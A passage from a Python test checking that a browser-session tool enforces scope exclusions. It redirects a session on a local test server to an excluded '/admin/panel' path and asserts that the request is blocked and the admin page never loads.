                tmp_path,
                url=f"http://{host}:{port}/public",
                scope_exclusions=(exclusion,),
            )
        )
        assert opened["status"] == "ok"
        sid = opened["session_id"]

        browser_session_impl(
            BrowserSessionActivityInput(
                action="execute_js",
                session_id=sid,
                script=f"location.href = 'http://{host}:{port}/admin/panel'",
            )
        )
        settled = browser_session_impl(
            BrowserSessionActivityInput(
                action="execute_js",
                session_id=sid,
                script="() => new Promise((resolve) => setTimeout(resolve, 600))",
            )
        )
        assert "result" in settled, settled

        session = bs._STORE._sessions[sid]  # pyright: ignore[reportPrivateUsage]
        blocked = session.browser.blocked_requests
        assert any("/admin/panel" in url for url in blocked), blocked
        dom = browser_session_impl(BrowserSessionActivityInput(action="get_dom", session_id=sid))
        assert "ADMIN PANEL" not in dom["text"], dom
    finally:
        server.shutdown()
        server.server_close()
